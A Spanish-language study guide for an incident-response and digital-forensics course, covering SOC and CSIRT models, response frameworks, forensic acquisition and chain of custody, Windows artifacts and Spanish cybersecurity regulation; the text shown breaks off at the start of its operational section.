# Guía de Estudio de Ciberseguridad, Respuesta a Incidentes y Forense Digital

## Introducción

Esta guía consolida y estructura los conceptos fundamentales sobre ciberseguridad, respuesta a incidentes (IR), normativa aplicable y análisis forense digital del **Curso de Respuesta a Incidentes en la Ciberseguridad (IFCT124)** impartido en **TecnoCampus (Universitat Pompeu Fabra)** — Cohorte Septiembre–Diciembre 2025.

El objetivo es servir como apunte técnico y operativo completo para profesionales y estudiantes, abarcando los cuatro módulos oficiales del programa:
1. **Módulo 1:** Gestión de respuesta a incidentes (10h).
2. **Módulo 2:** Recogida de datos y gestión de alarmas (40h).
3. **Módulo 3:** Recomendaciones de buenas prácticas y marco regulador (24h).
4. **Módulo 4:** Desarrollo práctico de una respuesta a un incidente y casos reales (12h).

---

### 📑 Índice Rápido y Accesos Directos

- [Parte I: Gestión de Respuesta a Incidentes (Módulo 1)](#parte-i-gestión-de-respuesta-a-incidentes-módulo-1)
- [Parte II: Modelos, Marcos de Trabajo y Ciclo de Vida IR](#parte-ii-modelos-marcos-de-trabajo-y-ciclo-de-vida-ir)
- [Parte III: Recogida de Datos, Forense Digital y Gestión de Alarmas (Módulo 2)](#parte-iii-recogida-de-datos-forense-digital-y-gestión-de-alarmas-módulo-2)
- [Parte IV: Marco Regulador, ENS, Normativas y Buenas Prácticas (Módulo 3)](#parte-iv-marco-regulador-ens-normativas-y-buenas-prácticas-módulo-3)
- [Parte V: Desarrollo Operativo, Laboratorio y Comandos (Módulo 4)](#parte-v-desarrollo-operativo-laboratorio-y-comandos-módulo-4)
- [Parte VI: Mapa Completo de Herramientas y Recursos (con URLs)](#parte-vi-mapa-completo-de-herramientas-y-recursos-con-urls)
- [Parte VII: Casos Prácticos y Ejercicios de Clase](#parte-vii-casos-prácticos-y-ejercicios-de-clase)
- [Parte VIII: Plantillas Oficiales (Evidencias, Custodia e Informes)](#parte-viii-plantillas-oficiales-evidencias-custodia-e-informes)
- [Parte IX: Checklists Operativos (Accesos Directos para GitHub)](#parte-ix-checklists-operativos-accesos-directos-para-github)

> **Nota de mantenimiento del repositorio:** Quedan fuera de este archivo Markdown únicamente los recursos binarios pesados (capturas de pantalla originales de herramientas, archivos `.pcap`/`.evtx`/logs de práctica y el entorno `docker-compose` de laboratorio para VPS).

---

## Parte I: Gestión de Respuesta a Incidentes (Módulo 1)

### 1. El Panorama de Amenazas (Threat Landscape)

Comprender quién ataca, cómo entra y qué persigue es el primer paso para diseñar una defensa y una estrategia de respuesta eficaz.

#### Vectores de Entrada Principales
- **Sustracción de Credenciales:** Principal origen de los ataques (citado como el **71%**). Se produce mediante:
  - **Phishing / Spear Phishing / Vishing / Smishing:** Correos, llamadas suplantando soporte (ej. falso Microsoft) o SMS solicitando instalar apps con el 100% de permisos fuera de la tienda oficial.
  - **Ingeniería Social:** Redes sociales, canales en apps corporativas o *Fake Captcha* (ej. falsos reCAPTCHA que inducen a ejecutar comandos maliciosos).
  - **Malware:** *Infostealers*, extensiones maliciosas de navegador, *keyloggers*, troyanos adjuntos con macros (MaaS - *Malware as a Service*).
- **Explotación de Vulnerabilidades (0-day / N-day):** Fallos en sistemas expuestos (Citrix, VPNs, servidores web IIS/Apache) para obtener usuarios o ejecución remota de código.
- **Mala Praxis Interna:** Publicación accidental de tokens de administrador o consultas API en sitios públicos (ej. Pastebin).
- **Compromiso de la Cadena de Suministro (Supply Chain) y Credenciales en Deep/Dark Web:** Reutilización de contraseñas filtradas o software de terceros comprometido.

#### Actores de Amenazas y su Condicionamiento en la Respuesta

```mermaid
graph TD
    A[Actores de Amenazas] --> B[Geopolítico / Estado-Nación];
    A --> C[Hacktivista];
    A --> D[Económico / Cibercrimen];
    B --> B1[Motivación: Espionaje, sabotaje, APT];
    B1 --> B2[Estrategia IR: Sigilo sobre velocidad, caza silenciosa, erradicación coordinada];
    C --> C1[Motivación: Ideológica, política, reputacional];
    C1 --> C2[Estrategia IR: Comunicación/RRPP crítica, foco en web pública y filtraciones];
    D --> D1[Motivación: Beneficio económico rápido];
    D1 --> D2[Robo de fondos / Venta de datos / Extorsión y Ransomware];
    D2 --> D3[Estrategia IR: Velocidad y contención inmediata sobre sigilo];
```

#### Ecosistema del Cibercrimen y Capas de la Red
Los grupos criminales modernos (ej. LockBit, ALPHV/BlackCat, CL0P, Akira, Trigona, Black Basta, Conti, Vice Society) operan bajo modelos de negocio profesionalizados (**RaaS - Ransomware as a Service**): desarrolladores centrales, especialistas en accesos iniciales (*Initial Access Brokers* con credenciales válidas, control remoto o accesos VPN 24x7) y afiliados que ejecutan el ataque.

- **Capas de Internet (Surface, Deep & Dark Web):**
  - **Surface Web (Clearnet ~4%):** Contenido indexado por buscadores (incluye sitios de alto riesgo como *paste sites*, repositorios GitHub, Discord, Telegram, servicios de *filesharing*).
  - **Deep Web (~96%):** Webs autenticadas tras *paywalls* o credenciales (banca, correo, foros privados).
  - **Darknet:** Redes anonimizadas que requieren software o enrutamiento P2P específico (**TOR**, **I2P**, **ZeroNet**, **Freenet**, **Loki**, **IPFS**).

---

### 2. Modelos Organizativos de Defensa: SOC, CERT y CSIRT

#### El SOC (Security Operations Center)
Unidad centralizada que gestiona la seguridad de forma continua (operación, vigilancia e inteligencia).

```mermaid
graph TD
    subgraph SOC Core
        A[Monitorización y Detección] --> B(Análisis y Triaje);
        B --> C{Respuesta a Incidentes};
        D[Inteligencia de Amenazas / TI] --> A;
        C --> E[Reporting y Métricas];
        F[Gestión de Vulnerabilidades] --> A;
        C --> F;
        G[Desarrollo / Reglas / Casos de Uso] --> A;
        H[Ticketing] --> C;
    end
```

#### Modelos de Operación y Madurez (Tiers / Model Inert SOC)
1. **Tier 1 (SM - Security Monitoring):** Triaje inicial, filtrado de alertas, categorización, descarte de falsos positivos y cierre de incidentes rutinarios/baja severidad.
2. **Tier 2 (SM / IR):** Validación de segundo nivel, determinación del alcance (*scoping*), análisis proactivo de logs (*hunting*), análisis básico/dinámico de malware y respuesta en *endpoint*.
3. **Tier 3 (IR / Hunting):** Contención, erradicación, planificación de remediación, comunicaciones del incidente, determinación de causa raíz (*Root Cause Analysis*) y reporte de métricas.
4. **Tier 4 (IR Breach Surge / TI):** Soporte en brechas graves, inteligencia de amenazas, análisis de campañas, ingeniería inversa avanzada y forense digital (*DFIR*).
5. **SOC Manager:** Estrategia alineada al negocio, aprobación y priorización de casos de uso.

#### Diferencia entre Proveedores Externos de Defensa
- **SOC (Externo):** Monitoriza a partir de **TUS** herramientas.
- **MSSP (Managed Security Service Provider):** Emplea las herramientas **del proveedor** para la monitorización y gestión.
- **MDR (Managed Detection and Response):** Responden activamente mediante despliegue y gestión de **EDR/XDR** (a menudo vinculados a pólizas/seguros de ciberresponsabilidad).

#### CERT vs. CSIRT y Otras Nomenclaturas (CCN-STIC-810)
Dado que **CERT** (*Computer Emergency Response Team*, originado en Carnegie Mellon tras el gusano Morris de 1988) es una marca registrada, suelen emplearse términos equivalentes: **CSIRT** (*Computer Security Incident Response Team*), **IRT**, **CIRT**, **CIRC**, **SERT** o **ERI**.

**Modelos Organizativos de un CERT/CSIRT:**
- **Organización Independiente:** Entidad propia con directivos y empleados dedicados, financiada por patrocinadores o miembros.
- **Integrado en Organización Preexistente:** Funciona como un departamento interno con autonomía variable.
- **Modelo "Campus":** Un CERT "madre" central y unidades distribuidas más pequeñas (ideal para universidades o multinacionales).
- **Basado en el Voluntariado:** Equipos *ad hoc* de especialistas que colaboran voluntariamente (ej. redes WARP).

**Parámetros, Autoridad y Relación con la Comunidad:**
- **Parámetros de dimensionamiento:** Tamaño de la comunidad (*Constituency*), nivel de servicio (`24x7x365`, `next business day`, `best effort`), promoción, plan estratégico y proceso de maduración (mínimo ~2 años para consolidarse).
- **Tipos de Autoridad:** *Completa* (ordena e implanta medidas), *Compartida* (colabora y decide conjuntamente con IT), *Nula* (solo asesoramiento) e *Indirecta* (presión vía organización patrocinadora).
- **Relación:** *Contractual* (con SLAs, acuerdos de confidencialidad y cuotas) o *Informal* (acceso abierto o registro básico).

#### Catálogo de Servicios de un CERT/CSIRT (CCN-STIC-810)

| Servicios Reactivos | Servicios Proactivos | Gestión de la Calidad de la Seguridad |
| :--- | :--- | :--- |
| • Alertas y advertencias<br>• Tratamiento y análisis de incidentes<br>• Respuesta *in situ* y asistencia remota<br>• Apoyo y coordinación de respuesta<br>• Tratamiento, análisis y respuesta a vulnerabilidades | • Comunicados y anuncios<br>• Observatorio tecnológico<br>• Auditorías y evaluaciones de seguridad<br>• **Threat Hunting** / Detección de intrusos<br>• Monitorización de redes y listas de configuración segura<br>• Desarrollo de herramientas de seguridad | • Análisis de riesgos<br>• Continuidad de negocio (BCP) y recuperación ante desastres (DRP)<br>• Consultoría y sensibilización<br>• Educación / Formación<br>• Evaluación o certificación de productos |

---

### 3. Equipos de Coordinación, Organismos y Foros (CSIRTs)

#### Ámbitos de Actuación y Competencias en España (CCN-STIC-810 / 817)

```mermaid
graph LR
    A[Administración Pública] --> A1[CCN-CERT]
    B[Infraestructuras Críticas / Sectores Estratégicos] --> B1[CNPIC + CCN-CERT]
    C[PYMES y Ciudadanos] --> C1[INCIBE-CERT antes INTECO-CERT]
    D[Universidades y Centros de Investigación] --> D1[IRIS-CERT]
    E[Sector Privado / Servicios Propios] --> E1[CERTs Privados]
    F[Ámbito Autonómico] --> F1[Agència Ciberseguretat Catalunya / CSIRT-CV / Andalucía-CERT]
    G[Defensa / Militar] --> G1[ESP-DEF-CERT / MCCE]
```

- **CCN-CERT (Centro Criptológico Nacional - CNI):** CERT Gubernamental/Nacional para las Administraciones Públicas (Estatal, Autonómica y Local), sistemas clasificados y coordinador nacional técnico de respuesta en incidentes graves (RD-ley 12/2018 / ENS). Gestiona los sistemas de alerta temprana **SAT-SARA**, **SAT-INET** y **SAT-ICS**.
- **INCIBE-CERT (antes INTECO-CERT):** Referencia para ciudadanos, PYMES, empresas privadas y operadores de servicios esenciales privados en España.
- **CNPIC (Centro Nacional de Protección de Infraestructuras Críticas):** Ministerio del Interior. Custodia el catálogo de Infraestructuras Críticas y protege los **12 sectores estratégicos** (Ley 8/2011 y RD 704/2011: Energía, TIC, Financiero, Sanitario, Espacio, Investigación, Alimentación, Agua, Transportes, Nuclear, Química y Administración).
- **IRIS-CERT:** Servicio de seguridad de RedIRIS para la comunidad académica y científica española.
- **CSIRTs Autonómicos:** **Agència de Ciberseguretat de Catalunya** (sucesora de CESICAT), **CSIRT-CV** (Comunidad Valenciana), **Andalucía-CERT**.
- **Asociaciones y Foros Nacionales:** **CSIRT.es** (asociación de equipos de respuesta españoles) y **Foro ABUSES** (coordinación con ISPs).

#### Foros y Organismos Internacionales
- **FIRST (*Forum of Incident Response and Security Teams*):** Principal asociación mundial de CSIRTs ("red de confianza" global).
- **ENISA (*European Union Agency for Cybersecurity*):** Agencia de la UE para la seguridad de redes e información.
- **TERENA / TF-CSIRT / Trusted Introducer (TI):** Red europea de acreditación, directorio y colaboración entre CSIRTs.
- **EGC Group (*European Government CERTs Group*):** Grupo informal de cooperación operativa entre CERTs gubernamentales europeos (incluye al CCN-CERT).
- **NCIRC (*NATO Computer Incident Response Capability*):** Capacidad de respuesta ante incidentes de la OTAN (Bruselas).
- **FS-ISAC:** Foro internacional de intercambio de inteligencia frente a amenazas del sector financiero.

---

## Parte II: Modelos, Marcos de Trabajo y Ciclo de Vida IR

### 1. Ciclo de Respuesta NIST SP 800-61r2 (Versión Circular)

Es el estándar de facto para la gestión de incidentes. Destaca por su naturaleza **circular y retroalimentada**, donde la fase final alimenta la preparación futura:

```mermaid
graph LR
    A[1. Preparación] --> B[2. Detección y Análisis];
    B --> C[3. Contención, Erradicación y Recuperación];
    C --> B;
    C --> D[4. Actividad Post-Incidente];
    D --> A;
```

- **Preparación:** Disponer de herramientas (SIEM, EDR, sondas), listas de contacto, planes (**CIRP**, **BCP**, **DRP**), **Playbooks** (flujo con pasos, condiciones, ramas, aprobaciones y evidencias) y **Runbooks**.
- **Detección y Análisis:** Distinguir entre **precursores** (indicio de que *puede* ocurrir un incidente, ej. escáneres de vulnerabilidades o anuncio de nuevo exploit) e **indicadores** (indicio de que *está* ocurriendo o ha ocurrido, ej. alerta de EDR, logs de login fallidos). Diferenciar **Evento** (cualquier suceso), **Alerta** (señal de herramienta) e **Incidente** (violación o amenaza inminente con impacto real/probable).
- **Contención, Erradicación y Recuperación:** Ciclo iterativo (si durante la erradicación se hallan nuevos equipos infectados, se vuelve a Detección y Análisis).
  - *Nota Entornos OT (NISTIR 8428):* En entornos industriales/OT la contención suele ser más conservadora por seguridad física y continuidad del proceso.
- **Actividad Post-Incidente:** Reunión de lecciones aprendidas (recomendada dentro de las 2 semanas posteriores en incidentes mayores), informe final, mejora de detecciones y *Tabletop exercises*.

### 2. Modelo Lineal / ISO (NIST CSF & ISO/IEC 27035)

En paralelo al modelo circular de gestión operativa, se emplean marcos lineales para estructurar la postura de seguridad y las etapas secuenciales de un incidente:

```mermaid
graph LR
    subgraph Marco Funcional
        F1[Identificar] --> F2[Proteger] --> F3[Detectar] --> F4[Responder] --> F5[Recuperar]
    end
```

```mermaid
graph LR
    subgraph Flujo Lineal IR
        L1[Preparación] --> L2[Identificación] --> L3[Contención] --> L4[Erradicación] --> L5[Recuperación] --> L6[Recapitulación]
    end
```

### 3. Cyber Kill Chain (Lockheed Martin)

Modela las 7 fases secuenciales de un ciberataque desde la perspectiva del atacante. Ayuda a identificar en qué eslabón cortar el ataque:

```mermaid
graph LR
    K1[1. Reconocimiento] --> K2[2. Armamento / Weaponization] --> K3[3. Entrega / Delivery] --> K4[4. Explotación] --> K5[5. Instalación] --> K6[6. Mando y Control / C2] --> K7[7. Acciones en el Objetivo]
```

### 4. MITRE ATT&CK®

Base de conocimiento global de tácticas (el "porqué") y técnicas/subtécnicas (el "cómo") observadas en adversarios reales. En IR se utiliza para **mapear TTPs observadas, guiar hipótesis y dirigir el Threat Hunting**.

```mermaid
graph LR
    M1[Initial Access] --> M2[Execution] --> M3[Persistence] --> M4[Privilege Escalation] --> M5[Defense Evasion] --> M6[Credential Access] --> M7[Discovery] --> M8[Lateral Movement] --> M9[Collection] --> M10[Command & Control] --> M11[Exfiltration] --> M12[Impact]
```

### 5. Modelo Diamante (Diamond Model of Intrusion Analysis)

Analiza cada evento malicioso mediante 4 vértices interrelacionados y permite trazar **Hilos de Actividad** entre múltiples víctimas y adversarios a lo largo de las fases de la Kill Chain:

```mermaid
graph TD
    ADV((Adversario)) --- CAP((Capacidad / Herramienta))
    ADV --- INF((Infraestructura))
    CAP --- VIC((Víctima))
    INF --- VIC
```

- **Ejes clave:** Adversario (quién), Capacidad (malware/técnica), Infraestructura (IPs, dominios, C2), Víctima (objetivo/activos). Permite correlacionar si un mismo adversario ataca a la *Víctima 1*, pivota hacia la *Víctima 2* o comparte infraestructura con un *Hilo de Actividad 3*.

### 6. Estrategia de Prevención por Capas (5 Controles)

De base a cima, cubriendo Datacenter, Oficinas, Sucursales, Cloud, Usuarios Remotos, Smartphones e IoT:
1. **Control 1 - Segmentación:** Redes separadas (VLANs, DMZs) con firewalls intermedios que bloqueen movimiento lateral.
2. **Control 2 - Detección de Intrusiones y Malware:** EDR, IDS/IPS, filtros de correo.
3. **Control 3 - Sandboxing:** Detonación controlada de ficheros y URLs sospechosas antes de llegar al usuario.
4. **Control 4 - DLP (Data Loss Prevention):** Control y alerta ante salida anómala de datos sensibles.
5. **Control 5 - Behaviour Analytics (UEBA):** Detección basada en anomalías de comportamiento de usuarios y entidades.

---

## Parte III: Recogida de Datos, Forense Digital y Gestión de Alarmas (Módulo 2)

### 1. Estándares Forenses de Referencia
- **ISO/IEC 27037:** Directrices para la identificación, recolección, adquisición y preservación de evidencia digital, asegurando la **cadena de custodia** e **integridad** para validez procesal.
- **NIST SP 800-86:** Guía para la integración de técnicas forenses en la respuesta a incidentes (análisis de datos, evaluación de impacto y buenas prácticas).
- **RFC 3227:** Buenas prácticas para la recolección y archivado de evidencias digitales (incluye el orden de volatilidad).

### 2. Orden de Volatilidad y Adquisición

Recolectar siempre de lo **más volátil (efímero)** a lo **menos volátil (persistente)**:

```mermaid
graph TD
    A[1. Altamente Volátil: Registros CPU, caché CPU, tabla de rutas, caché ARP] --> B[2. Volátil: Memoria RAM del sistema, archivos temporales / procesos en memoria]
    B --> C[3. No Volátil: Datos en disco duro, logs remotos en SIEM, backups]
```

> **Regla de Oro de la RAM:** *Todo lo que llega a ser ejecutado por la CPU pasa sí o sí por la memoria RAM.*

#### Forense en Vivo (Live) vs. Post-Mortem (Dead)

| Característica | Forense en Vivo (Live Forensics) | Forense Post-Mortem (Dead Forensics) |
| :--- | :--- | :--- |
| **Estado del Sistema** | Encendido (en ejecución). | Apagado (también aplicable a HDDs, USBs). |
| **Ventaja Principal** | Permite adquirir RAM y sortear cifrado de disco (ej. BitLocker/VeraCrypt montado). | Método forense más completo e íntegro; no altera el disco. |
| **Desventaja Principal** | La propia adquisición modifica el estado del sistema/evidencia; recuperación limitada de archivos borrados. | No se puede adquirir la memoria RAM; datos quedan cifrados si el disco lo estaba. |

### 3. Protocolo de Campo, Preservación y Cadena de Custodia

Pasos obligatorios ante una adquisición física o lógica:
1. **Delimitar el área:** Nadie entra ni sale sin control; confirmar alcance físico (una oficina, varias empresas).
2. **Bitácora y Horario:** Anotar hora exacta de llegada **siempre con zona horaria (ej. UTC+2)** y listar a todas las personas presentes.
3. **Reportaje fotográfico:** Usar preferiblemente **cámara compacta dedicada** (no móvil personal) para fotografiar equipos, puertos, etiquetas y discos de origen (modelo, S/N, capacidad).
4. **Consentimiento y Cifrado:** Recabar documento de consentimiento firmado (con representante de la persona si aplica). Preguntar siempre si hay cifrado (**BitLocker / VeraCrypt**) y solicitar las claves de recuperación.
5. **Hardware y Aislamiento:**
   - La máquina del analista forense **siempre debe estar OFFLINE**.
   - **NUNCA enchufar un USB sospechoso directamente** ni trabajar sobre el dispositivo original. Usar **bloqueadores de escritura por hardware (*Writeblockers*)** (ej. Tableau T35u/T35es, TD3) o *dongles* de profilaxis USB.
   - Llevar discos de destino limpios de igual o mayor tamaño físico que el origen.
6. **Integridad mediante Hash (¡Atención a Colisiones!):**
   - Calcular siempre **SHA-256** (o SHA-512) en origen y destino.
   - **¿Está permitido usar MD5 o SHA-1 en tablas de evidencias? NO.** Son algoritmos obsoletos vulnerables a **colisiones de hash** (dos entradas distintas generan el mismo hash), lo que compromete la unicidad y validez legal de la prueba.
   - *Nota:* Si un disco tiene sectores dañados físicos, puede fallar el cálculo de hash.
7. **Cadena de Custodia:** Registrar cada transferencia (quién entrega, quién recibe, fecha/hora, motivo, método, hash). **El último que firma la cadena es legalmente el custodio responsable de la evidencia.** Para evidencias web o correos públicos, se pueden usar servicios de certificación como **eGarante** (genera PDF + hash del zip).
8. **Resguardo físico y digital:** Cajas fuertes, armarios con llave/control de acceso, precintos y control estricto de acceso.

### 4. Fuentes de Datos, Detección y Tecnologías de Red

#### Plataformas DR y Visibilidad
- **EDR (Endpoint Detection and Response):** Monitoriza y protege *endpoints* locales (aísla equipos, recoge telemetría). Requiere protección **Antitampering** (contraseña que impide detener o desinstalar el agente).
- **XDR (Extended Detection and Response):** Integra telemetría de *endpoints*, red, correo y cloud para correlación unificada.
- **NDR (Network Detection and Response):** Analiza el tráfico de red (ej. *Darktrace*, *Netskope*) a menudo apoyado en IA y **Network TAPs** (dispositivos físicos o lógicos que duplican el tráfico para enviarlo a análisis).
- **SIEM / SOAR:** El SIEM centraliza, normaliza y correlaciona logs (requiere **sincronización NTP** en toda la infra). El SOAR automatiza la recolección, el análisis y la respuesta mediante *Playbooks*.

#### Conceptos Clave de Red y Tráfico
- **Beacon:** Comunicación periódica programada que un *backdoor* o implante (ej. Cobalt Strike) realiza hacia el servidor C2 en intervalos de tiempo regulares.
- **Standard DNS vs. DNS over HTTPS (DoH):**
  - *Standard DNS (UDP/53):* Peticiones en texto claro; el equipo de seguridad puede ver *queries* y respuestas.
  - *DoH (TCP/443):* Cifrado vía TLS dentro de HTTPS; el equipo de seguridad **no puede ver las queries** si no realiza inspección SSL/TLS.
- **Tabla de Referencia Rápida de Subredes (CIDR):**

| Máscara de Subred | Prefijo CIDR | Direcciones IP Totales |
| :--- | :--- | :--- |
| `255.255.255.0` | `/24` | 256 |
| `255.255.255.128` | `/25` | 128 |
| `255.255.255.192` | `/26` | 64 |
| `255.255.255.224` | `/27` | 32 |
| `255.255.255.240` | `/28` | 16 |
| `255.255.255.248` | `/29` | 8 |
| `255.255.255.252` | `/30` | 4 |
| `255.255.255.254` | `/31` | 2 |
| `255.255.255.255` | `/32` | 1 |

### 5. Artefactos Digitales Clave (Windows)

- **Sistema de Archivos (`$MFT`):** *Master File Table* en NTFS. Contiene metadatos y marcas temporales (Reglas de Tiempo de Windows **MACB**: *Modified, Accessed, Created, MFT Entry Modified*).
  - Diferencia forense crítica entre los atributos **`$STANDARD_INFORMATION`** (puede ser manipulado por herramientas de *timestomping*) y **`$FILENAME`** (solo modificado por el kernel; útil para detectar manipulaciones y movimientos de archivos).
  - Visualización rápida: **WizTree** o herramientas de **Eric Zimmerman** (ej. *MFTECmd*, *Timeline Explorer*).
- **Ejecución de Aplicaciones y Evidencia:**
  - **Prefetch (`C:\Windows\Prefetch`):** Registra ejecutables lanzados recientemente y cuántas veces se ejecutaron.
  - **Shimcache (`AppCompatCache`):** Clave de registro (`SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache`) que guarda rutas y fechas de modificación de ejecutables, incluso tras ser borrados.
  - **Windows 10 Timeline (`ActivitiesCache.db`):** Base de datos SQLite en `C:\Users\<perfil>\AppData\Local\ConnectedDevicesPlatform\<account-ID>\` con ruta completa, hora inicio/fin, archivos abiertos y URLs visitadas.
  - **BAM / DAM:** *Background Activity Moderator* / *Desktop Activity Moderator* en el registro.
- **Historial y Temporales de Usuario:**
  - **Historial de PowerShell (`PSReadLine`):** `C:\Users\<usuario>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`.
  - **Caché de adjuntos de Outlook:** `C:\Users\<usuario>\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\...`.
  - **Registro de Windows (Regedit):** Claves de persistencia (`Run`, `RunOnce`, servicios, tareas).
- **Event Logs de Windows (IDs críticos de investigación):**
  - *Security:* `4624` (Login exitoso), `4634` (Logoff), `4672` (Privilegios especiales asignados), `4673` (Uso de servicio con privilegios), `4778`/`4779` (Reconexión/desconexión sesión Terminal Services), `1102` (Log de auditoría borrado).
  - *System:* `104` (Log de sistema borrado).
  - *TerminalServices / RDP:* `21`, `22`, `23`, `24` (LocalSessionManager), `1024`, `1026`, `1027`, `1029` (RDPClient), `1149` (RemoteConnectionManager - autenticación exitosa RDP).
  - *Windows Defender / AV:* `1116` (Detección de malware), `51` (Symantec).

---

## Parte IV: Marco Regulador, ENS, Normativas y Buenas Prácticas (Módulo 3)

### 1. Normativa de Protección de Datos y Ciberseguridad
- **RGPD (Reglamento UE 2016/679) y LOPD-GDD (LO 3/2018):**
  - Obligación de notificar brechas de datos personales a la autoridad competente (ej. **AEPD** en España) en un plazo máximo de **72 horas** desde que se tiene constancia, y coordinación con el **DPD/DPO** (Delegado de Protección de Datos) y asesoría jurídica.
- **Directiva NIS (UE 2016/1148) / RD-ley 12/2018 (y evolución NIS2):**
  - Regula la seguridad de las redes y sistemas de información para **Operadores de Servicios Esenciales (OSE)** y proveedores de servicios digitales, incluyendo el impacto en la cadena de empresas suministradoras. Establece la figura obligatoria del Responsable de Seguridad de la Información y la coordinación nacional técnica por el CCN-CERT en casos de especial gravedad.
- **Ley PIC (Ley 8/2011 y RD 704/2011):** Protección de Infraestructuras Críticas.
- **Esquema Nacional de Seguridad (ENS - RD 3/2010, RD 951/2015 y actualización RD 311/2022):**
  - Principios básicos, requisitos mínimos (Art. 11 Política de Seguridad, Art. 24 Gestión de Incidentes: detección/reacción frente a código dañino y registro para mejora continua) y medidas de seguridad (Marco Organizativo, Operacional y de Protección).
  - **Metodología y herramienta oficial de análisis y gestión de riesgos:** **MAGERIT** (metodología) y **PILAR** (herramienta).
  - **Guías CCN-STIC:** Destacan la Serie 400 (`CCN-STIC 403` Gestión de Incidentes) y la Serie 800 (`CCN-STIC 810` Creación CERT/CSIRT, `CCN-STIC 817` Gestión de Ciberincidentes en el ENS).

### 2. Taxonomía, Peligrosidad, Impacto y Seguimiento (CCN-STIC-817)

#### Taxonomía Oficial de Ciberincidentes (Resumen)
1. **Contenido abusivo:** Spam, delitos de odio, pornografía infantil/contenido violento.
2. **Contenido dañino:** Sistema infectado, conexión a Servidor C&C, distribución o configuración de malware.
3. **Obtención de información:** Escaneo de redes (*scanning*), análisis de paquetes (*sniffing*), ingeniería social.
4. **Intento de intrusión:** Explotación de vulnerabilidades conocidas (CVE), intentos de fuerza bruta sobre credenciales, ataque desconocido (0-day).
5. **Intrusión:** Compromiso de cuenta con/sin privilegios, compromiso de aplicaciones (ej. SQLi), robo físico.
6. **Disponibilidad:** DoS, DDoS, mala configuración, sabotaje físico, interrupciones externas.
7. **Compromiso de la información:** Acceso no autorizado, modificación no autorizada (incluye cifrado por ransomware), pérdida de datos.
8. **Fraude:** Uso no autorizado de recursos, derechos de autor, suplantación, phishing.
9. **Vulnerable:** Criptografía débil (POODLE/FREAK), amplificador DDoS (open-resolvers, NTP monlist), servicios expuestos (Telnet, RDP, VNC), revelación de información (SNMP, Redis), sistema vulnerable.
10. **Otros / APT:** Amenazas Persistentes Avanzadas dirigidas.

#### Escala de Peligrosidad, Obligación de Notificación y Cierre (Tabla CCN-STIC-817)
La peligrosidad real se calcula cruzando la **peligrosidad del atacante/incidente** con el **tipo de víctima** (desde ciudadano hasta Infraestructura Crítica / Gobierno Central):

| Nivel | Peligrosidad | Obligación de Notificar al CCN-CERT (ENS) | Cierre automático sin respuesta en LUCIA |
| :--- | :--- | :--- | :--- |
| **L1** | **BAJO** | No | 21 días naturales |
| **L2** | **MEDIO** | No | 30 días naturales |
| **L3** | **ALTO** | **Sí** | 45 días naturales |
| **L4** | **MUY ALTO** | **Sí** | 90 días naturales |
| **L5** | **CRÍTICO** | **Sí** | 120 días naturales |

*Nota sobre Impacto Potencial:* Se evalúa atendiendo a afectación a la Seguridad Nacional o vida humana, Infraestructuras Críticas, % de sistemas afectados (>90% Crítico, >75% Muy Alto, >50% Alto), duración de la interrupción, esfuerzo de resolución en **Jornadas-Persona (JP)** (>100 JP Crítico), impacto económico en % del PIB, extensión geográfica y daño reputacional.

#### Sistema de Ventanilla Única y Plataforma LUCIA
- **Sistema de Ventanilla Única:** La víctima notifica inicialmente a su CERT/CSIRT de referencia (CCN-CERT o INCIBE-CERT) mediante formulario único (marcando si aplica RGPD, ENS, NIS, PIC, BDE), el cual sincroniza unidireccionalmente con las autoridades competentes (AEPD, CNPIC, ESP-DEF-CERT, etc.) y con Fuerzas y Cuerpos de Seguridad del Estado.
- **LUCIA (Listado Unificado de Coordinación de Incidentes y Amenazas):** Basada en **RT / RT-IR** (*Request Tracker for Incident Response*) vía servicios REST. Permite gestionar tickets en el ENS con taxonomía común, sincronización **unidireccional** (el organismo reporta metadatos de contexto al nodo central) o **bidireccional** (sondas SAT-SARA, SAT-INET, SAT-ICS) y **notificación a terceros**.
- **Estados posibles en LUCIA:** *Abierto*, *Cerrado (Resuelto y con respuesta)*, *Cerrado (Resuelto y sin respuesta)*, *Cerrado (Sin impacto)*, *Cerrado (Falso positivo)*, *Cerrado (Sin resolución y con respuesta)*, *Cerrado (Sin resolución y sin respuesta)*.

#### Métricas e Indicadores (CCN-STIC-817 y SOC)
- **M1:** Alcance del sistema (% servicios categorías ALTA y MEDIA adscritos).
- **M2 / M3:** Resolución de incidentes impacto ALTO / MEDIO (percentiles `T(50)` y `T(90)` días desde notificación).
- **M4:** Recursos consumidos (`#horas dedicadas a incidentes / #horas contratadas seguridad TIC`, objetivo `< 20%`).
- **M5 / M6:** Estado de cierre sin respuesta general (`< 10%`) y en incidentes MUY ALTA/CRÍTICA (`0%`).
- **KPIs habituales de eficacia en SOC:** **MTTD** (*Mean Time To Detect*) y **MTTR** (*Mean Time To Respond/Recover*).

### 3. Estándares de Detección, Intercambio y Ética Profesional
- **Estándares de reglas y compartición:** **SIGMA** (formato genérico de reglas para SIEM), **YARA** (patrones de malware), **STIX/TAXII** (intercambio de inteligencia), **IODEF (RFC 3067)**, **IDMEF (RFC 4765)**, **CVE / CVSS** (identificación y puntuación de vulnerabilidades), **RFC 2350** (carta de presentación de un CSIRT).
- **Plataformas de Ticketing/SIEM del Módulo 3:** `RTIR`, `OTRS`, `LUCIA`, `DFIR-IRIS`, `OSSIM` (SIEM), `Snort` (IDS).
- **Principios de Ética Profesional y Validez Procesal:**
  - *Empatía y tacto* en el trato con víctimas o personal estresado en la primera llamada.
  - *Transparencia y rigor:* No ocultar ni inventar nada; documentar explícitamente las **limitaciones de la investigación** (rotación de logs, falta de RAM, ausencia de SIEM).
  - *Escepticismo profesional:* **"No creerle ciegamente al forense / dudar siempre"**; verificar indicios antes de declararlos evidencia concluyente (ej. una firma JA3 no es prueba definitiva por sí sola).
  - *Política ante pagos de Ransomware:* **No se recomienda pagar** (no garantiza recuperación y financia al crimen); la decisión final siempre corresponde a dirección, legal/negocio y autoridades competentes.

---

## Parte V: Desarrollo Operativo, Laboratorio y Comandos (Módulo 4)

### 1. Flujo Operativo de Respuesta en Clase (Step 1 a Step 4)

Todo incidente exige abrir inmediatamente **Bitácoras** (del equipo IR, del incidente/timeline, de limitaciones y de mejoras detectadas). *Nota práctica: En la bitácora del incidente no se anota "a qué hora pedimos algo", sino los hechos y hallazgos confirmados.*

